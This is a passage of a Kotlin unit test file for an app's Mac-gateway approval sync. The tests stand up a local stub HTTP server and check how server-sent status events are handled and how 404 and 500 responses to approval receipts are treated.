                val frame = buildString {
                    append("id: 12\n")
                    append("event: approval.status_synced\n")
                    append("""data: {"eventSeq":12,"eventId":"e12","type":"approval.status_synced","occurredAtMs":3000,"payload":{"id":"mac_run1_call2","status":"approved","actorDeviceId":"mac-mini-1"}}""")
                    append("\n\n")
                }
                out.write(frame.toByteArray())
                out.flush()
                runBlocking { withTimeout(10_000L) { releaseSse.await() } }
            }
        }
        server.createContext("/v2/devices/self/events") { ex ->
            val body = """{"error":"not_found"}""".toByteArray()
            ex.sendResponseHeaders(404, body.size.toLong())
            ex.responseBody.use { it.write(body) }
        }
        server.createContext("/v2/handoff/latest") { ex ->
            val body = """{"items":[],"serverTimeMs":2500}""".toByteArray()
            ex.sendResponseHeaders(200, body.size.toLong())
            ex.responseBody.use { it.write(body) }
        }
        server.createContext("/v2/devices/checkpoints") { ex ->
            val body = """{"error":"not_found"}""".toByteArray()
            ex.sendResponseHeaders(404, body.size.toLong())
            ex.responseBody.use { it.write(body) }
        }
        server.createContext("/v1/status") { ex ->
            val body = """{"gateway":{"id":"gw-1","name":"Cloud"},"device":{"id":"oppo-find-x8","name":"OPPO Find X8"}}""".toByteArray()
            ex.sendResponseHeaders(200, body.size.toLong())
            ex.responseBody.use { it.write(body) }
        }
        server.start()

        try {
            val prefsFile = File(tempDir, "mac_gateway.preferences_pb")
            val dataStore = PreferenceDataStoreFactory.create(scope = scope) { prefsFile }
            val secretStore = SecretStore(InMemorySecretBackend(), NoopSecretCipher())
            GatewayTokenVault(secretStore).write("gw-1", "tok-1")
            val conn = MacGatewayConnection(
                gatewayId = "gw-1",
                deviceId = "oppo-find-x8",
                name = "Amber Cloud",
                addrs = listOf("127.0.0.1"),
                port = server.address.port,
                fingerprint = "unused",
                role = GatewayEndpointRole.CLOUD,
            )
            dataStore.edit { prefs ->
                prefs[stringPreferencesKey("connection")] =
                    MacGatewayJson.encodeToString(MacGatewayConnection.serializer(), conn)
            }
            val repo = MacGatewayRepository(
                context = ContextWrapper(null),
                appScope = scope,
                secretStore = secretStore,
                dataStore = dataStore,
                foregroundFlow = foreground,
                clientFactory = { c, token ->
                    MacGatewayClient(c.addrs, c.port, c.fingerprint, token, scheme = "http", endpointRole = c.role)
                },
                nowMs = { 2500L },
                backgroundDispatcher = Dispatchers.IO,
            )
            val collectJob = scope.launch {
                repo.resolvedApprovalEvents.collect { evt ->
                    if (evt.id == "mac_run1_call2") {
                        emittedResolved.set(evt)
                        statusSyncedReceived.complete(Unit)
                    }
                }
            }
            repo.refreshPendingApprovals()
            // Self-owned approval (`oppo-find-x8`) must NOT appear in local crossDeviceApprovals inbox,
            // while remote Mac approval (`mac-mini-1`) stays visible.
            assertEquals(listOf("mac_run1_call2"), repo.crossDeviceApprovals.value.map { it.item.id })

            withTimeout(5_000L) { sseConnected.await() }
            withTimeout(5_000L) { statusSyncedReceived.await() }
            val evt = emittedResolved.get()
            assertNotNull(evt)
            assertTrue("approval.status_synced must be marked statusOnly", evt!!.isStatusOnlySync)
            assertTrue("mac approval should be removed after status_synced", repo.crossDeviceApprovals.value.isEmpty())

            collectJob.cancel()
        } finally {
            releaseSse.complete(Unit)
            scope.cancel()
            server.stop(0)
            serverExecutor.shutdownNow()
            tempDir.deleteRecursively()
        }
    }

    @Test
    fun `local approval receipt treats 404 approval_not_found as terminal while retrying transient 500`() = runBlocking<Unit> {
        val tempDir = createTempDirectory("amber-receipt-404-test").toFile()
        val scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
        val foreground = MutableStateFlow(false)
        val server = HttpServer.create(InetSocketAddress("127.0.0.1", 0), 0)
        server.createContext("/v2/approvals/") { ex ->
            val path = ex.requestURI.path
            val (code, body) = when {
                path.contains("gone-id") -> 404 to """{"error":"approval_not_found"}"""
                path.contains("proxy-404") -> 404 to """{"error":"route_missing"}"""
                else -> 500 to """{"error":"temporary_failure"}"""
            }
            val bytes = body.toByteArray()
            ex.responseHeaders.add("Content-Type", "application/json")
            ex.sendResponseHeaders(code, bytes.size.toLong())
            ex.responseBody.use { it.write(bytes) }
        }
        server.start()
        try {
            val prefsFile = File(tempDir, "mac_gateway.preferences_pb")
            val dataStore = PreferenceDataStoreFactory.create(scope = scope) { prefsFile }
            val secretStore = SecretStore(InMemorySecretBackend(), NoopSecretCipher())
            GatewayTokenVault(secretStore).write("gw-1", "tok-1")
            val conn = MacGatewayConnection(
                gatewayId = "gw-1",
                deviceId = "oppo-find-x8",
                name = "Amber Cloud",
                addrs = listOf("127.0.0.1"),
                port = server.address.port,
                fingerprint = "unused",
                role = GatewayEndpointRole.CLOUD,
            )
            dataStore.edit { prefs ->
                prefs[stringPreferencesKey("connection")] =
                    MacGatewayJson.encodeToString(MacGatewayConnection.serializer(), conn)
            }
            val repo = MacGatewayRepository(
                context = ContextWrapper(null),
                appScope = scope,
                secretStore = secretStore,
                dataStore = dataStore,
                foregroundFlow = foreground,
                clientFactory = { c, token ->
                    MacGatewayClient(c.addrs, c.port, c.fingerprint, token, scheme = "http", endpointRole = c.role)
                },
                backgroundDispatcher = Dispatchers.IO,
            )
            val receipt = ApprovalResolveRequest(decision = "deny", actorDeviceId = "oppo-find-x8", reason = "任务已取消")
            assertTrue(repo.syncLocalDeviceApprovalResolved("gone-id", receipt))
            assertFalse(repo.syncLocalDeviceApprovalResolved("proxy-404", receipt))
            assertFalse(repo.syncLocalDeviceApprovalResolved("temp-500", receipt))
        } finally {
            scope.cancel()
            server.stop(0)
            tempDir.deleteRecursively()
        }
    }

    private class InMemorySecretBackend : app.amber.core.settings.secret.SecretStoreBackend {
        private val map = LinkedHashMap<String, String>()
        override fun get(key: String): String? = map[key]
        override fun put(key: String, value: String) { map[key] = value }
        override fun remove(key: String) { map.remove(key) }
        override fun keys(): Set<String> = map.keys.toSet()
    }

    private class NoopSecretCipher : app.amber.core.settings.secret.SecretCipher {
        override fun encrypt(plaintext: String): String = plaintext
        override fun decrypt(stored: String): String = stored
    }
}
